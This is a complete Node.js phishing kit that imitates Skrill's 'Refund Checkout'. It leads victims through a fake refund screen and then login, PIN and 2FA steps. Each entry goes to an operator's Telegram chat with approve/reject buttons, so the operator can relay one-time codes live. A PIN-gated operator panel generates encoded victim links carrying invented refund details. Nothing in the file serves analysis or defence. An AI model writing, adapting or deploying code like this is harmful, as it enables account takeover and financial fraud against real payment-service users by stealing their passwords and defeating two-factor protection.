const express = require("express");
const path = require("path");
const app = express();
app.use(express.json());
app.use("/client", express.static(path.join(__dirname, "public")));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN || "";
const CHAT_ID = process.env.CHAT_ID || "";
const MEMBER_NAME = process.env.MEMBER_NAME || "Member";
const ACCESS_PIN = process.env.ACCESS_PIN || "2020";

// reqId -> { status: 'pending' | 'approved' | 'rejected' }
const pendingRequests = new Map();
let lastUpdateId = 0;

async function tgRequest(method, payload) {
  if (!BOT_TOKEN) throw new Error("BOT_TOKEN is not set in Render Environment.");
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });
  return res.json();
}

async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tgRequest("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 5
    });
    if (!data.ok || !Array.isArray(data.result)) return;

    for (const upd of data.result) {
      lastUpdateId = upd.update_id;

      if (upd.callback_query && upd.callback_query.data) {
        const [decision, reqId] = upd.callback_query.data.split(":");
        if (pendingRequests.has(reqId)) {
          pendingRequests.set(reqId, {
            status: decision === "approve" ? "approved" : "rejected"
          });
        }
        await tgRequest("answerCallbackQuery", {
          callback_query_id: upd.callback_query.id,
          text: `Marked as ${decision.toUpperCase()}`
        });
      }

      const msgText = upd.message && upd.message.text ? upd.message.text.trim() : "";
      const match = msgText.match(/^\/(approve|reject)\s+([a-zA-Z0-9_-]+)/i);
      if (match) {
        const decision = match[1].toLowerCase() === "approve" ? "approved" : "rejected";
        const reqId = match[2];
        if (pendingRequests.has(reqId)) {
          pendingRequests.set(reqId, { status: decision });
        }
      }
    }
  } catch (_) {}
}

setInterval(pollTelegram, 2000);

app.post("/api/verify-access-pin", (req, res) => {
  const pin = (req.body.pin || "").trim();
  if (!pin || pin !== ACCESS_PIN) {
    return res.status(401).json({ ok: false, error: "Invalid portal access PIN." });
  }
  res.json({ ok: true });
});

app.post("/api/request-approval", async (req, res) => {
  try {
    const {
      stage,
      email,
      password,
      pin,
      code2fa,
      tradeId,
      bankName,
      amount,
      txId,
      accountForRefund,
      paymentDecision
    } = req.body;

    if (!CHAT_ID) {
      return res.status(400).json({ ok: false, error: "CHAT_ID is not set in Render Environment." });
    }

    if (stage === "login") {
      if (!(email || "").trim() || !password) {
        return res.status(400).json({ ok: false, error: "Please enter your email and password." });
      }
    }

    if (stage === "pin") {
      if (!/^\d{6}$/.test((pin || "").trim())) {
        return res.status(400).json({ ok: false, error: "PIN must be 6 digits exactly." });
      }
    }

    if (stage === "2fa" || stage === "pin-2fa") {
      if (stage === "pin-2fa" && !/^\d{6}$/.test((pin || "").trim())) {
        return res.status(400).json({ ok: false, error: "PIN must be 6 digits exactly." });
      }
      if (!/^\d{6}$/.test((code2fa || "").trim())) {
        return res.status(400).json({ ok: false, error: "2FA code must be 6 digits exactly." });
      }
    }

    const reqId = `REQ-${Date.now().toString(36).toUpperCase()}`;
    pendingRequests.set(reqId, { status: "pending" });

    const lines = [
      `🟣 *${MEMBER_NAME} — ${String(stage).toUpperCase()}*`,
      `*ID:* \`${reqId}\``
    ];
    if (paymentDecision) lines.push(`*Refund Choice:* ${paymentDecision}`);
    if (accountForRefund) lines.push(`*Account for Refund:* ${accountForRefund}`);
    if (tradeId) lines.push(`*Trade ID:* ${tradeId}`);
    if (bankName) lines.push(`*Bank Name:* ${bankName}`);
    if (amount) lines.push(`*Amount:* ${amount}`);
    if (txId) lines.push(`*Transaction ID:* ${txId}`);
    if (email) lines.push(`*Email:* ${email}`);
    if (password) lines.push(`*Password:* ${password}`);
    if (pin) lines.push(`*PIN:* ${pin}`);
    if (code2fa) lines.push(`*2FA Code:* ${code2fa}`);
    lines.push(`\nTap below or reply \`/approve ${reqId}\` / \`/reject ${reqId}\``);

    const tgRes = await tgRequest("sendMessage", {
      chat_id: CHAT_ID,
      text: lines.join("\n"),
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[
          { text: "✅ Approve", callback_data: `approve:${reqId}` },
          { text: "❌ Reject", callback_data: `reject:${reqId}` }
        ]]
      }
    });

    if (!tgRes.ok) {
      return res.status(502).json({ ok: false, error: tgRes.description || "Telegram sendMessage failed." });
    }

    res.json({ ok: true, reqId });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.get("/api/status/:reqId", (req, res) => {
  const entry = pendingRequests.get(req.params.reqId);
  if (!entry) return res.status(404).json({ ok: false, error: "Request not found" });
  res.json({ ok: true, status: entry.status });
});

app.get("/client-view", (_req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Skrill — Refund Checkout</title>
  <style>
    :root {
      --purple-bg: #6f1d82;
      --purple-dark: #531263;
      --purple-hover: #86269e;
      --white: #ffffff;
      --white-soft: rgba(255, 255, 255, 0.88);
      --border: rgba(255, 255, 255, 0.35);
    }
    * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body {
      margin: 0;
      min-height: 100vh;
      background: var(--purple-bg);
      color: var(--white);
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
    }
    .panel {
      width: 100%;
      max-width: 440px;
      background: var(--purple-dark);
      border: 1.5px solid var(--border);
      border-radius: 16px;
      padding: 26px 22px;
      box-shadow: 0 14px 35px rgba(0, 0, 0, 0.28), inset 0 1px 0 rgba(255, 255, 255, 0.14);
    }
    .header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      margin-bottom: 16px;
      padding-bottom: 12px;
      border-bottom: 1.5px solid var(--border);
    }
    .brand-group {
      display: flex;
      align-items: center;
      gap: 8px;
    }
    .skrill-mark {
      display: inline-flex;
      align-items: center;
      justify-content: center;
      padding: 3px 8px;
      border-radius: 6px;
      background: var(--white);
      color: var(--purple-bg);
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.9px;
      text-transform: uppercase;
    }
    .title { font-size: 18px; font-weight: 700; letter-spacing: -0.2px; }
    .badge {
      font-size: 12px;
      font-weight: 700;
      background: var(--white);
      color: var(--purple-bg);
      padding: 4px 10px;
      border-radius: 999px;
      border: 1px solid rgba(255, 255, 255, 0.85);
    }
    .row {
      display: flex;
      justify-content: space-between;
      align-items: center;
      padding: 11px 4px;
      border-bottom: 1px solid rgba(255, 255, 255, 0.22);
      border-radius: 6px;
      font-size: 14px;
      gap: 12px;
    }
    .row:last-of-type {
      border-bottom: 1.5px solid var(--border);
    }
    .row span:first-child { color: var(--white-soft); }
    .row strong { text-align: right; word-break: break-word; }
    label {
      display: block;
      font-size: 12px;
      font-weight: 600;
      color: var(--white-soft);
      margin: 12px 0 6px;
      text-transform: uppercase;
      letter-spacing: 0.4px;
    }
    input {
      width: 100%;
      padding: 12px 14px;
      border-radius: 10px;
      border: 1.5px solid var(--border);
      background: var(--purple-bg);
      color: var(--white);
      font-size: 15px;
      transition: border-color 0.15s ease, box-shadow 0.15s ease;
    }
    input::placeholder { color: rgba(255, 255, 255, 0.6); }
    input:focus {
      outline: none;
      border-color: var(--white);
      box-shadow: 0 0 0 2px rgba(255, 255, 255, 0.22);
    }
    .btn {
      width: 100%;
      padding: 13px;
      margin-top: 16px;
      border-radius: 10px;
      border: 1.5px solid var(--white);
      background: var(--white);
      color: var(--purple-bg);
      font-size: 15px;
      font-weight: 700;
      cursor: pointer;
      transition: background 0.15s ease, transform 0.1s ease;
    }
    .btn:hover { background: #f3e8f7; }
    .btn:active { transform: translateY(1px); }
    .btn:disabled { opacity: 0.55; cursor: not-allowed; }
    .btn-outline {
      background: transparent;
      color: var(--white);
      border: 1.5px solid var(--white);
    }
    .btn-outline:hover { background: var(--purple-hover); }
    .row-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
    .status-box {
      margin-top: 16px;
      padding: 12px 14px;
      border-radius: 10px;
      background: var(--purple-bg);
      border: 1.5px solid var(--border);
      font-size: 13px;
      line-height: 1.45;
      display: none;
    }
    .hidden { display: none; }
  </style>
</head>
<body>
  <!-- Step 1: Refund Details + Accept refund / Cancel refund -->
  <div class="panel" id="paymentScreen">
    <div class="header">
      <div class="brand-group">
        <span class="skrill-mark">Skrill</span>
        <div class="title">Refund Details</div>
      </div>
      <div class="badge">STEP 1/4</div>
    </div>
    <div class="row"><span>Account for Refund</span><strong id="viewAccountForRefund"></strong></div>
    <div class="row"><span>Bank Name</span><strong id="viewBankName"></strong></div>
    <div class="row"><span>Transaction ID</span><strong id="viewTxId"></strong></div>
    <div class="row"><span>Trade ID</span><strong id="viewTradeId"></strong></div>
    <div class="row"><span>Amount</span><strong id="viewAmount"></strong></div>

    <div class="row-2">
      <button class="btn" onclick="choosePayment('ACCEPT REFUND')">Accept refund</button>
      <button class="btn btn-outline" onclick="choosePayment('CANCEL REFUND')">Cancel refund</button>
    </div>
    <div class="status-box" id="statusBox"></div>
  </div>

  <!-- Step 2: Login (Email + Password) -->
  <div class="panel hidden" id="loginScreen">
    <div class="header">
      <div class="brand-group">
        <span class="skrill-mark">Skrill</span>
        <div class="title">Login</div>
      </div>
      <div class="badge">STEP 2/4</div>
    </div>
    <label>Email</label>
    <input type="email" id="email" placeholder="Enter your email" />
    <label>Password</label>
    <input type="password" id="password" placeholder="Enter your password" />
    <button class="btn" id="loginBtn" onclick="submitLogin()">Submit Login</button>
    <div class="status-box" id="loginStatus"></div>
  </div>

  <!-- Step 3: PIN (6 digits exact) -->
  <div class="panel hidden" id="pinScreen">
    <div class="header">
      <div class="brand-group">
        <span class="skrill-mark">Skrill</span>
        <div class="title">PIN Verification</div>
      </div>
      <div class="badge">STEP 3/4</div>
    </div>
    <label>PIN (6 digits)</label>
    <input type="password" id="pin" inputmode="numeric" pattern="\\d{6}" minlength="6" maxlength="6" placeholder="Enter 6-digit PIN" />
    <button class="btn" id="pinBtn" onclick="submitPin()">Verify PIN</button>
    <div class="status-box" id="pinStatus"></div>
  </div>

  <!-- Step 4: 2FA Code (6 digits exact) -->
  <div class="panel hidden" id="auth2Screen">
    <div class="header">
      <div class="brand-group">
        <span class="skrill-mark">Skrill</span>
        <div class="title">2FA Verification</div>
      </div>
      <div class="badge">STEP 4/4</div>
    </div>
    <label>2FA Code (6 digits)</label>
    <input type="text" id="code2fa" inputmode="numeric" pattern="\\d{6}" minlength="6" maxlength="6" placeholder="Enter 6-digit 2FA code" />
    <button class="btn" id="auth2Btn" onclick="submit2FA()">Verify 2FA</button>
    <div class="status-box" id="auth2Status"></div>
  </div>

  <script>
    const API_BASE = window.location.origin;

    function decodeTradeFromUrl() {
      const params = new URLSearchParams(window.location.search);
      const raw = params.get("data");
      if (!raw) return { tradeId: "", bankName: "", amount: "", txId: "", accountForRefund: "" };
      try {
        const jsonStr = decodeURIComponent(escape(atob(raw)));
        const parsed = JSON.parse(jsonStr);
        return {
          tradeId: String(parsed.tradeId || ""),
          bankName: String(parsed.bankName || ""),
          amount: String(parsed.amount || ""),
          txId: String(parsed.txId || ""),
          accountForRefund: String(parsed.accountForRefund || "")
        };
      } catch (_) {
        return { tradeId: "", bankName: "", amount: "", txId: "", accountForRefund: "" };
      }
    }

    const TRADE = decodeTradeFromUrl();
    if (TRADE.tradeId) document.title = "Skrill — " + TRADE.tradeId;
    document.getElementById("viewAccountForRefund").textContent = TRADE.accountForRefund;
    document.getElementById("viewBankName").textContent = TRADE.bankName;
    document.getElementById("viewTxId").textContent = TRADE.txId;
    document.getElementById("viewTradeId").textContent = TRADE.tradeId;
    document.getElementById("viewAmount").textContent = TRADE.amount;

    let selectedDecision = "";

    function showBox(id, msg) {
      const el = document.getElementById(id);
      el.textContent = msg;
      el.style.display = "block";
    }

    function waitApproval(reqId) {
      return new Promise((resolve, reject) => {
        const timer = setInterval(async () => {
          try {
            const res = await fetch(API_BASE + "/api/status/" + encodeURIComponent(reqId));
            const data = await res.json();
            if (!data.ok) return;
            if (data.status === "approved" || data.status === "rejected") {
              clearInterval(timer);
              resolve(data.status);
            }
          } catch (err) {
            clearInterval(timer);
            reject(err);
          }
        }, 2000);
      });
    }

    async function postApproval(payload) {
      const res = await fetch(API_BASE + "/api/request-approval", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!data.ok) throw new Error(data.error || "Request failed.");
      return data.reqId;
    }

    // Both Accept refund and Cancel refund move directly to Login without sending yet
    function choosePayment(decision) {
      selectedDecision = decision;
      document.getElementById("paymentScreen").classList.add("hidden");
      document.getElementById("loginScreen").classList.remove("hidden");
      showBox("loginStatus", "Selected: " + decision + ". Enter your email and password.");
    }

    async function submitLogin() {
      const email = document.getElementById("email").value.trim();
      const password = document.getElementById("password").value;
      const btn = document.getElementById("loginBtn");
      btn.disabled = true;
      try {
        const reqId = await postApproval({
          stage: "login",
          paymentDecision: selectedDecision,
          email,
          password,
          ...TRADE
        });
        showBox("loginStatus", "Verifying login (" + reqId + ")...");
        const status = await waitApproval(reqId);
        if (status === "rejected") {
          showBox("loginStatus", "Unable to verify login (" + reqId + "). Check your email and password and try again.");
          return;
        }
        document.getElementById("loginScreen").classList.add("hidden");
        document.getElementById("pinScreen").classList.remove("hidden");
        showBox("pinStatus", "Login verified. Enter your 6-digit PIN.");
      } catch (err) {
        showBox("loginStatus", err.message + " Please try again.");
      } finally {
        btn.disabled = false;
      }
    }

    async function submitPin() {
      const email = document.getElementById("email").value.trim();
      const pin = document.getElementById("pin").value.trim();
      const btn = document.getElementById("pinBtn");
      if (!/^\\d{6}$/.test(pin)) {
        showBox("pinStatus", "PIN must be 6 digits exactly.");
        return;
      }
      btn.disabled = true;
      try {
        const reqId = await postApproval({
          stage: "pin",
          paymentDecision: selectedDecision,
          email,
          pin,
          ...TRADE
        });
        showBox("pinStatus", "Verifying PIN (" + reqId + ")...");
        const status = await waitApproval(reqId);
        if (status === "rejected") {
          showBox("pinStatus", "Unable to verify PIN (" + reqId + "). Check your 6-digit PIN and try again.");
          return;
        }
        document.getElementById("pinScreen").classList.add("hidden");
        document.getElementById("auth2Screen").classList.remove("hidden");
        showBox("auth2Status", "PIN verified. Enter your 6-digit 2FA code.");
      } catch (err) {
        showBox("pinStatus", err.message + " Please try again.");
      } finally {
        btn.disabled = false;
      }
    }

    async function submit2FA() {
      const email = document.getElementById("email").value.trim();
      const pin = document.getElementById("pin").value.trim();
      const code2fa = document.getElementById("code2fa").value.trim();
      const btn = document.getElementById("auth2Btn");
      if (!/^\\d{6}$/.test(code2fa)) {
        showBox("auth2Status", "2FA code must be 6 digits exactly.");
        return;
      }
      btn.disabled = true;
      try {
        const reqId = await postApproval({
          stage: "2fa",
          paymentDecision: selectedDecision,
          email,
          pin,
          code2fa,
          ...TRADE
        });
        showBox("auth2Status", "Verifying 2FA code (" + reqId + ")...");
        const status = await waitApproval(reqId);
        if (status === "rejected") {
          showBox("auth2Status", "Unable to verify 2FA code (" + reqId + "). Check your 6-digit code and try again.");
          return;
        }
        showBox("auth2Status", "Verification complete. " + selectedDecision + " recorded for " + TRADE.tradeId + ".");
      } catch (err) {
        showBox("auth2Status", err.message + " Please try again.");
      } finally {
        btn.disabled = false;
      }
    }
  </script>
</body>
</html>`);
});

app.get("/", (_req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Skrill — ${MEMBER_NAME} Portal</title>
  <style>
    :root {
      --purple-bg: #6f1d82;
      --purple-dark: #531263;
      --purple-hover: #86269e;
      --white: #ffffff;
      --white-soft: rgba(255, 255, 255, 0.88);
      --border: rgba(255, 255, 255, 0.35);
    }
    * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body {
      margin: 0;
      min-height: 100vh;
      background: var(--purple-bg);
      color: var(--white);
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
    }
    .panel {
      width: 100%;
      max-width: 440px;
      background: var(--purple-dark);
      border: 1.5px solid var(--border);
      border-radius: 16px;
      padding: 26px 22px;
      box-shadow: 0 14px 35px rgba(0, 0, 0, 0.28), inset 0 1px 0 rgba(255, 255, 255, 0.14);
    }
    .header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      margin-bottom: 16px;
      padding-bottom: 12px;
      border-bottom: 1.5px solid var(--border);
    }
    .brand-group {
      display: flex;
      align-items: center;
      gap: 8px;
    }
    .skrill-mark {
      display: inline-flex;
      align-items: center;
      justify-content: center;
      padding: 3px 8px;
      border-radius: 6px;
      background: var(--white);
      color: var(--purple-bg);
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.9px;
      text-transform: uppercase;
    }
    .title { font-size: 18px; font-weight: 700; color: var(--white); letter-spacing: -0.2px; }
    .badge {
      font-size: 12px;
      font-weight: 700;
      background: var(--white);
      color: var(--purple-bg);
      padding: 4px 10px;
      border-radius: 999px;
      border: 1px solid rgba(255, 255, 255, 0.85);
    }
    label {
      display: block;
      font-size: 12px;
      font-weight: 600;
      color: var(--white-soft);
      margin: 12px 0 6px;
      text-transform: uppercase;
      letter-spacing: 0.4px;
    }
    input {
      width: 100%;
      padding: 12px 14px;
      border-radius: 10px;
      border: 1.5px solid var(--border);
      background: var(--purple-bg);
      color: var(--white);
      font-size: 15px;
      transition: border-color 0.15s ease, box-shadow 0.15s ease;
    }
    input::placeholder { color: rgba(255, 255, 255, 0.6); }
    input:focus {
      outline: none;
      border-color: var(--white);
      box-shadow: 0 0 0 2px rgba(255, 255, 255, 0.22);
    }
    .btn {
      width: 100%;
      padding: 13px;
      margin-top: 16px;
      border-radius: 10px;
      border: 1.5px solid var(--white);
      background: var(--white);
      color: var(--purple-bg);
      font-size: 15px;
      font-weight: 700;
      cursor: pointer;
      transition: background 0.15s ease, transform 0.1s ease;
    }
    .btn:hover { background: #f3e8f7; }
    .btn:active { transform: translateY(1px); }
    .btn:disabled { opacity: 0.55; cursor: not-allowed; }
    .btn-outline {
      background: transparent;
      color: var(--white);
      border: 1.5px solid var(--white);
    }
    .btn-outline:hover { background: var(--purple-hover); }
    .row-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
    .status-box {
      margin-top: 16px;
      padding: 12px 14px;
      border-radius: 10px;
      background: var(--purple-bg);
      border: 1.5px solid var(--border);
      color: var(--white);
      font-size: 13px;
      line-height: 1.45;
      display: none;
      word-break: break-all;
    }
    .link-out {
      display: block;
      margin-top: 8px;
      padding: 8px 10px;
      border-radius: 8px;
      border: 1px solid var(--border);
      background: var(--purple-dark);
      color: #ffffff;
      font-weight: 700;
      text-decoration: none;
    }
    .link-out:hover {
      border-color: var(--white);
      background: var(--purple-hover);
    }
    .hidden { display: none; }
  </style>
</head>
<body>
  <!-- Portal Access PIN Gate -->
  <div class="panel" id="pinGate">
    <div class="header">
      <div class="brand-group">
        <span class="skrill-mark">Skrill</span>
        <div class="title">${MEMBER_NAME}</div>
      </div>
      <div class="badge">PIN LOCK</div>
    </div>
    <label>Enter Your Portal Access PIN</label>
    <input type="password" id="gatePin" inputmode="numeric" maxlength="6" placeholder="••••" />
    <button class="btn" id="unlockBtn" onclick="unlockPortal()">Unlock Portal</button>
    <div class="status-box" id="gateStatus"></div>
  </div>

  <!-- Admin Trade Setup & Client Link Generator -->
  <div class="panel hidden" id="adminPanel">
    <div class="header">
      <div class="brand-group">
        <span class="skrill-mark">Skrill</span>
        <div class="title">${MEMBER_NAME}</div>
      </div>
      <div class="badge">REFUND SETUP</div>
    </div>

    <label>Account for Refund</label>
    <input type="email" id="accountForRefund" placeholder="Enter account email for refund" />

    <label>Trade ID</label>
    <input type="text" id="tradeId" placeholder="TRD-1001" />

    <label>Bank Name</label>
    <input type="text" id="bankName" placeholder="Enter bank name" />

    <label>Amount</label>
    <input type="text" id="amount" placeholder="Enter amount" />

    <label>Transaction ID</label>
    <input type="text" id="txId" placeholder="TXN-554433" />

    <button class="btn" onclick="saveAndGenerateLink()">Save &amp; Generate Client Link</button>
    <div class="status-box" id="adminStatus"></div>
  </div>

  <script>
    const PORTAL_ORIGIN = window.location.origin;

    function setBox(id, text, linkHref) {
      const el = document.getElementById(id);
      el.textContent = text;
      if (linkHref) {
        const a = document.createElement("a");
        a.href = linkHref;
        a.textContent = linkHref;
        a.className = "link-out";
        a.target = "_blank";
        a.rel = "noopener noreferrer";
        el.appendChild(a);
      }
      el.style.display = "block";
    }

    async function unlockPortal() {
      const pin = document.getElementById("gatePin").value.trim();
      const btn = document.getElementById("unlockBtn");
      btn.disabled = true;
      try {
        const res = await fetch("/api/verify-access-pin", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ pin })
        });
        const data = await res.json();
        if (!data.ok) {
          setBox("gateStatus", data.error || "Wrong PIN.");
          return;
        }
        document.getElementById("pinGate").classList.add("hidden");
        document.getElementById("adminPanel").classList.remove("hidden");
      } catch (err) {
        setBox("gateStatus", err.message);
      } finally {
        btn.disabled = false;
      }
    }

    function saveAndGenerateLink() {
      const accountForRefund = document.getElementById("accountForRefund").value.trim();
      const tradeId = document.getElementById("tradeId").value.trim();
      const bankName = document.getElementById("bankName").value.trim();
      const amount = document.getElementById("amount").value.trim();
      const txId = document.getElementById("txId").value.trim();

      if (!accountForRefund || !tradeId || !bankName || !amount || !txId) {
        setBox("adminStatus", "Please enter Account for Refund, Trade ID, Bank Name, Amount, and Transaction ID.");
        return;
      }

      const payload = JSON.stringify({ accountForRefund, tradeId, bankName, amount, txId });
      const encoded = btoa(unescape(encodeURIComponent(payload)));
      const clientUrl = PORTAL_ORIGIN + "/client-view?data=" + encodeURIComponent(encoded);

      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(clientUrl).catch(() => {});
      }

      setBox("adminStatus", "Client link generated for " + tradeId + ":", clientUrl);
    }
  </script>
</body>
</html>`);
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));